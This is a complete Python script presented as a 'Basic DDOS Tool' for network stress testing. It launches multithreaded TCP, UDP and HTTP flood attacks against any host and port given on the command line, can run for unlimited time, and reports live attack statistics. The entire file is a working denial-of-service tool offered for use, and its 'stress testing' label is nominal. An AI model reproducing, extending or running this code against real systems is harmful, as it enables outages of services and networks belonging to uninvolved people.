import socket
import threading
import time
import sys
import random
import string
from argparse import ArgumentParser

# Global variables for statistics tracking
stats = {
    'requests_sent': 0,
    'requests_failed': 0,
    'start_time': 0,
    'running': False,
    'lock': threading.Lock()
}

def generate_random_data(size):
    """Generate random data for packet"""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=size))

def tcp_flood(target, port, duration, thread_id, max_requests_per_thread):
    """TCP Flood Attack"""
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    end_time = time.time() + duration if duration > 0 else float('inf')
    requests_count = 0
    
    while (duration == -1 or time.time() < end_time) and stats['running']:
        if max_requests_per_thread > 0 and requests_count >= max_requests_per_thread:
            break
            
        try:
            client.connect((target, port))
            client.send(generate_random_data(1024).encode())
            client.close()
            
            with stats['lock']:
                stats['requests_sent'] += 1
                requests_count += 1
                
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        except:
            with stats['lock']:
                stats['requests_failed'] += 1
            try:
                client.close()
            except:
                pass
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def udp_flood(target, port, duration, thread_id, max_requests_per_thread):
    """UDP Flood Attack"""
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    end_time = time.time() + duration if duration > 0 else float('inf')
    requests_count = 0
    
    while (duration == -1 or time.time() < end_time) and stats['running']:
        if max_requests_per_thread > 0 and requests_count >= max_requests_per_thread:
            break
            
        try:
            client.sendto(generate_random_data(1024).encode(), (target, port))
            with stats['lock']:
                stats['requests_sent'] += 1
                requests_count += 1
        except:
            with stats['lock']:
                stats['requests_failed'] += 1

def http_flood(target, port, duration, thread_id, max_requests_per_thread):
    """HTTP Flood Attack"""
    end_time = time.time() + duration if duration > 0 else float('inf')
    requests_count = 0
    
    while (duration == -1 or time.time() < end_time) and stats['running']:
        if max_requests_per_thread > 0 and requests_count >= max_requests_per_thread:
            break
            
        try:
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            client.connect((target, port))
            
            # Create basic HTTP GET request
            request = f"GET / HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n"
            client.send(request.encode())
            client.close()
            
            with stats['lock']:
                stats['requests_sent'] += 1
                requests_count += 1
        except:
            with stats['lock']:
                stats['requests_failed'] += 1

def stats_monitor(total_requests):
    """Display statistics every second"""
    last_sent = 0
    last_failed = 0
    last_time = stats['start_time']
    
    while stats['running']:
        current_time = time.time()
        elapsed = current_time - stats['start_time']
        
        with stats['lock']:
            current_sent = stats['requests_sent']
            current_failed = stats['requests_failed']
        
        sent_per_sec = current_sent - last_sent
        failed_per_sec = current_failed - last_failed
        
        # Calculate success rate
        total_req = current_sent + current_failed
        success_rate = 0
        if total_req > 0:
            success_rate = (current_sent / total_req) * 100
        
        # Clear previous line and display new information
        sys.stdout.write("\r" + " " * 100 + "\r")  # Clear line
        
        # Build status message
        status_msg = f"Time: {elapsed:.1f}s | Sent: {sent_per_sec}/s | Failed: {failed_per_sec}/s | Total Success: {current_sent} | Total Failed: {current_failed} | Success Rate: {success_rate:.1f}%"
        
        # Add progress if total_requests is specified
        if total_requests > 0:
            progress = (current_sent / total_requests) * 100 if total_requests > 0 else 0
            status_msg += f" | Progress: {progress:.1f}%"
        
        sys.stdout.write(status_msg)
        sys.stdout.flush()
        
        last_sent = current_sent
        last_failed = current_failed
        time.sleep(1)
    
    # Display final statistics
    elapsed = time.time() - stats['start_time']
    with stats['lock']:
        final_sent = stats['requests_sent']
        final_failed = stats['requests_failed']
    
    total_req = final_sent + final_failed
    success_rate = 0
    if total_req > 0:
        success_rate = (final_sent / total_req) * 100
    
    avg_per_sec = 0
    if elapsed > 0:
        avg_per_sec = final_sent / elapsed
    
    print("\n" + "="*70)
    print("FINAL STATISTICS")
    print("="*70)
    if total_requests > 0:
        print(f"Target Requests: {total_requests}")
    else:
        print(f"Duration: Unlimited (until stopped)")
    print(f"Run Time: {elapsed:.1f} seconds")
    print(f"Total Requests Sent: {final_sent}")
    print(f"Total Requests Failed: {final_failed}")
    print(f"Success Rate: {success_rate:.1f}%")
    print(f"Average Speed: {avg_per_sec:.1f} requests/second")
    print("="*70)

def main():
    parser = ArgumentParser(
        description="Basic DDOS Tool - Network Stress Testing",
        epilog="Examples:\n"
               "  python script.py -u 192.168.1.1 -p 80 -t 100 -d 30 -m http\n"
               "  python script.py -u 192.168.1.1 -p 80 -t 50 -r 10000 -m tcp\n"
               "  python script.py -u example.com -p 80 -t 20 -r 5000 -d 60 -m http"
    )
    parser.add_argument("-u", "--url", required=True, help="Target URL or IP address")
    parser.add_argument("-p", "--port", type=int, required=True, help="Target port number")
    parser.add_argument("-t", "--threads", type=int, default=50, help="Number of threads (default: 50)")
    parser.add_argument("-d", "--duration", type=int, default=-1, help="Attack duration in seconds (default: unlimited)")
    parser.add_argument("-r", "--request", type=int, default=0, help="Number of requests to send (default: 0 = unlimited)")
    parser.add_argument("-m", "--method", choices=["tcp", "udp", "http"], default="tcp", 
                        help="Attack method: tcp, udp, http (default: tcp)")
    
    # If no arguments provided, show help
    if len(sys.argv) == 1:
        parser.print_help()
        sys.exit(0)
    
    args = parser.parse_args()
    
    target = args.url
    port = args.port
    threads = args.threads
    duration = args.duration
    max_requests = args.request
    method = args.method.lower()
    
    # Validate parameters
    if max_requests > 0 and duration > 0:
        print("[!] Both -d and -r specified. Will stop when either condition is met.")
    elif max_requests == 0 and duration == -1:
        print("[!] WARNING: Unlimited attack! Press Ctrl+C to stop.")
    
    # Reset statistics
    stats['requests_sent'] = 0
    stats['requests_failed'] = 0
    stats['start_time'] = time.time()
    stats['running'] = True
    
    # Calculate requests per thread
    max_requests_per_thread = 0
    if max_requests > 0:
        max_requests_per_thread = max_requests // threads
        if max_requests % threads != 0:
            max_requests_per_thread += 1
    
    # Display attack information
    print("\n" + "="*70)
    print("ATTACK INFORMATION")
    print("="*70)
    print(f"Target: {target}:{port}")
    print(f"Method: {method.upper()}")
    print(f"Threads: {threads}")
    if duration > 0:
        print(f"Duration: {duration} seconds")
    elif duration == -1:
        print(f"Duration: UNLIMITED")
    if max_requests > 0:
        print(f"Total Requests: {max_requests} (~{max_requests_per_thread} requests per thread)")
    else:
        print(f"Total Requests: UNLIMITED")
    print("="*70)
    print("\nReal-time statistics:")
    
    # Start statistics monitoring thread
    monitor_thread = threading.Thread(target=stats_monitor, args=(max_requests,))
    monitor_thread.daemon = True
    monitor_thread.start()
    
    # Create and start attack threads
    thread_list = []
    for i in range(threads):
        if method == "tcp":
            thread = threading.Thread(target=tcp_flood, args=(target, port, duration, i, max_requests_per_thread))
        elif method == "udp":
            thread = threading.Thread(target=udp_flood, args=(target, port, duration, i, max_requests_per_thread))
        elif method == "http":
            thread = threading.Thread(target=http_flood, args=(target, port, duration, i, max_requests_per_thread))
        
        thread_list.append(thread)
        thread.start()
    
    # Wait for all threads to complete
    for thread in thread_list:
        thread.join()
    
    # Stop monitoring and display final statistics
    stats['running'] = False
    time.sleep(1.1)  # Ensure monitor thread has time to display final statistics

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[!] Stopped by user")
        stats['running'] = False
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Error: {e}")
        sys.exit(1)